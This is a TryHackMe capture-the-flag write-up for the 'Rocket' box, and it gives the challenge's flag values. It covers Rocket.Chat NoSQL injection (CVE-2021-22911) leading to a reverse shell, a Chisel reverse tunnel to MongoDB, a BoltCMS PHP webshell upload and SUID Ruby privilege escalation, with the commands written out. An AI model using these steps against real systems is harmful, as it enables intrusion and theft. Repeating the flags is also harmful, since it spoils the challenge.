---
tags:
  - CTF
  - TryHackMe
  - writeup
  - boltcms
  - chisel
  - cve-2021-22911
  - docker
  - file-upload
  - linux
  - mongodb
  - nosqli
  - rocketchat
  - ruby-suid
  - vhost
  - web
  - linux-privesc
difficulty: Hard
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{9f87696626a585380d3c1697087e5b5b}
  user: THM{9f87696626a585380d3c1697087e5b5b}
  root: THM{6613b7f76a88b32230eac584b0e18cfd}
---

# Rocket — TryHackMe

## Summary
A Linux box running BoltCMS on `rocket.thm` and Rocket.Chat 3.12.1 on `chat.rocket.thm`. Exploit CVE-2021-22911 (blind NoSQL injection in Rocket.Chat password reset) to extract admin token → webhook RCE → Docker container shell. Pivot via Chisel to MongoDB inside the container network, extract DB credentials, use them on BoltCMS → file upload RCE → user flag. Escalate via SUID Ruby binary.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `THM{9f87696626a585380d3c1697087e5b5b}` |
| Root flag | `THM{6613b7f76a88b32230eac584b0e18cfd}` |

---

## Enumeration
```bash
nmap -sVC -p- --min-rate 5000 <IP>
# 22/SSH, 80/HTTP

# Fingerprint the web server
whatweb http://<IP>
# BoltCMS detected on rocket.thm

# Vhost fuzzing
ffuf -u http://<IP>/ -H "Host: FUZZ.thm" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt \
  -mc all -fs <default_size>
# Finds: chat.rocket.thm

echo "<IP> rocket.thm chat.rocket.thm" >> /etc/hosts

# Directory enum on main site
gobuster dir -u http://rocket.thm -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
# /bolt  (BoltCMS admin panel)
```

---

## Step 1 — CVE-2021-22911: Rocket.Chat NoSQL Injection → Admin Token

Rocket.Chat 3.12.1 has blind NoSQL injection in the `getPasswordPolicy` endpoint used during password reset. By sending regex-based payloads, the reset token for any user can be extracted character by character.

### Register a user account

```
http://chat.rocket.thm → Register
# Note your email address for use in the exploit
```

### Run the exploit

```bash
# Clone or use the exploit script
# CVE-2021-22911 — extracts admin reset token via NoSQL injection
# then uses webhook integration to trigger RCE

nc -lvnp 4444

python3 exploit.py \
  -u <your_registered_email> \
  -a admin@rocket.thm \
  -t http://chat.rocket.thm \
  -i <YOUR_IP> \
  -p 4444

# Shell lands — but you're in a Docker container, not the host
# Check with: cat /proc/1/cgroup
```

> [!warning] Container Shell, Not Host Shell
> Always verify where you landed with `cat /proc/1/cgroup` or checking for `/.dockerenv`. If you see docker cgroup paths, you are in a container and still need to pivot to the host.

The exploit chain:
1. Blind NoSQL injection extracts the admin's password reset token
2. Uses the token to reset admin password
3. Logs in as admin, creates a webhook integration
4. Webhook executes a reverse shell payload

---

## Step 2 — Pivot from Container to MongoDB

```bash
# Inside the Docker container
env
# MONGO_URL or similar env var points to MongoDB host (e.g., 172.17.0.4:27017)

# Chisel port forwarding — transfer binary to container
# On Kali:
./chisel server -p 8000 --reverse -v

> [!tip] Transferring Binaries to Minimal Containers
> Docker containers often lack `curl`, `wget`, and other transfer tools. Base64-encode the binary on your attack box, paste the string into the container, and decode it. Slow but reliable when nothing else works.

# On container (no curl/wget — use clipboard/base64):
# Base64-encode chisel on Kali, paste into container, decode
base64 -w 0 chisel > chisel.b64
# In container: echo "<b64>" | base64 -d > chisel && chmod +x chisel

# On container:
./chisel client <YOUR_IP>:8000 R:27017:172.17.0.4:27017
# Now MongoDB is accessible on your Kali at localhost:27017
```

```bash
# Connect to MongoDB from Kali
mongosh --host 127.0.0.1 --port 27017

# Enumerate databases
show dbs

# Find user credentials
use rocketchat
db.users.find({},{username:1, emails:1, services:1}).pretty()
# Extracts usernames and password hashes

# Or find admin password (may be plaintext in config collections)
db.rocketchat_settings.find({_id:/password/i}).pretty()
```

---

## Step 3 — BoltCMS Login → File Upload → User Flag

```bash
# Try MongoDB credentials against BoltCMS admin
# http://rocket.thm/bolt/login
# Username: admin or Terrance, Password: <from MongoDB>

# Once logged in to BoltCMS:
# Configuration → Main Configuration → config.yaml
# Add PHP to allowed extensions:
# accept_file_types: [ php, ... ]
# Also set: PHP is not restricted

> [!important] BoltCMS Config Modification Before Upload
> BoltCMS blocks PHP uploads by default. You must edit `config.yaml` through the admin panel to add `php` to `accept_file_types` before the file manager will accept a PHP shell.

# File Manager → upload PHP reverse shell
# Navigate to: Configuration → File Management → /files or /animal path
# Upload pentestmonkey shell as shell.php

nc -lvnp 5555
curl http://rocket.thm/files/shell.php
# Shell as www-data

cat /home/alvin/user.txt
# THM{9f87696626a585380d3c1697087e5b5b}
```

---

## Step 4 — SUID Ruby → Root

```bash
# Find SUID binaries
find / -perm -4000 -type f 2>/dev/null
# /usr/bin/ruby2.5  ← unusual SUID binary

> [!tip] SUID on Interpreted Language Runtimes
> Ruby, Python, Perl, and Node with SUID set are immediate privesc paths via GTFOBins. Most people only check for SUID bash or common binaries -- don't overlook scripting language interpreters.

# GTFOBins Ruby SUID escalation
/usr/bin/ruby2.5 -e 'Process::Sys.setuid(0); exec "/bin/bash"'

whoami
# root

cat /root/root.txt
# THM{6613b7f76a88b32230eac584b0e18cfd}
```

---

## Attack Chain Summary

```
BoltCMS on rocket.thm + Rocket.Chat on chat.rocket.thm (vhost)
  → CVE-2021-22911: blind NoSQL injection in password reset
  → Extract admin reset token character by character via regex
  → Reset admin password → login → webhook RCE → container shell

  → env shows MongoDB internal IP
  → Chisel reverse proxy → localhost:27017 forwards to container MongoDB
  → mongosh → rocketchat DB → extract credentials

  → Credentials → BoltCMS /bolt/login
  → Edit config.yaml to allow PHP uploads
  → Upload reverse shell → www-data shell
  → user flag in alvin's home

  → find SUID → /usr/bin/ruby2.5
  → ruby2.5 setuid(0) exec bash → root
```

---

## Key Concepts

**CVE-2021-22911 — Rocket.Chat Blind NoSQL Injection**
The `getPasswordPolicy` WebSocket method in Rocket.Chat ≤ 3.12.1 accepts a token parameter without sanitization. By sending MongoDB `$regex` operators (`{"token":{"$regex":"^A"}}`), an attacker can determine whether the token starts with each character — extracting it one character at a time. This yields the admin's password reset token without authentication, enabling full account takeover.

**Docker container pivot via environment variables**
Containers frequently expose internal network addresses in environment variables (`MONGO_URL`, `DB_HOST`, etc.). When a shell lands in a container, `env` is often the fastest path to discovering the internal network topology and pivot targets.

**Chisel reverse port forwarding**
Chisel is a TCP tunnel over HTTP/WebSocket. `chisel server --reverse` on the attacker accepts connections; `chisel client R:local_port:internal_host:internal_port` on the victim forwards an internal service to the attacker's localhost. Useful when the container has no direct internet access but can reach the attacker via the VPN.

**BoltCMS file upload via config modification**
BoltCMS restricts uploadable file types in `config.yaml`. An admin can edit this file directly through the web interface to add `php` to the allowed list, then upload a webshell via the file manager. Admin access = RCE by configuration change.

**SUID Ruby (GTFOBins)**
Ruby with SUID root set can call `Process::Sys.setuid(0)` to set UID to 0 before executing a shell. This is a well-documented GTFOBins technique. Any interpreted language binary (Python, Ruby, Perl, Node) with SUID set is an immediate privesc path.

---

## Tools

| Tool | Purpose |
|---|---|
| `ffuf` | Virtual host discovery |
| `whatweb` | CMS fingerprinting |
| CVE-2021-22911 exploit | NoSQL injection → Rocket.Chat admin takeover |
| `chisel` | Reverse TCP tunnel for container pivot |
| `mongosh` | MongoDB shell for credential extraction |
| BoltCMS Theme/File Editor | PHP file upload for RCE |
| `nc` | Reverse shell listener |

---

## Lessons Learned

1. **NoSQL injection in password reset flows is catastrophically underappreciated.** MongoDB `$regex` operator injection in a token parameter is undetectable without input sanitization. Any app storing tokens in MongoDB and reflecting them in queries needs parameterized lookups.

2. **Container environments expose their topology via environment variables.** `env` output in a container frequently reveals internal hostnames, credentials, and network addresses that weren't meant to be exposed. Developers configure these for app connectivity but forget they're readable by any code running in the container.

3. **CMS admin panels are code execution primitives.** BoltCMS config modification + file upload is the same pattern as WordPress Theme Editor. Any CMS admin login on a pentest is a critical finding — document it as RCE regardless of what other vulnerabilities exist.

4. **SUID audit applies to interpreted language runtimes too.** Most people check for SUID bash or sudo misconfigs. Ruby, Python, and Perl with SUID set are equally dangerous and show up less frequently on checklist-based audits.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `gobuster` | Directory brute-forcing |
| `ffuf` | Directory / parameter fuzzing |
| `chisel` | TCP tunnel / port forwarding |
| `netcat` | Reverse shell listener / networking |
| `curl` | HTTP requests / API interaction |
| `ssh` | Remote shell access |

---

*TryHackMe — Rocket | Pwned*
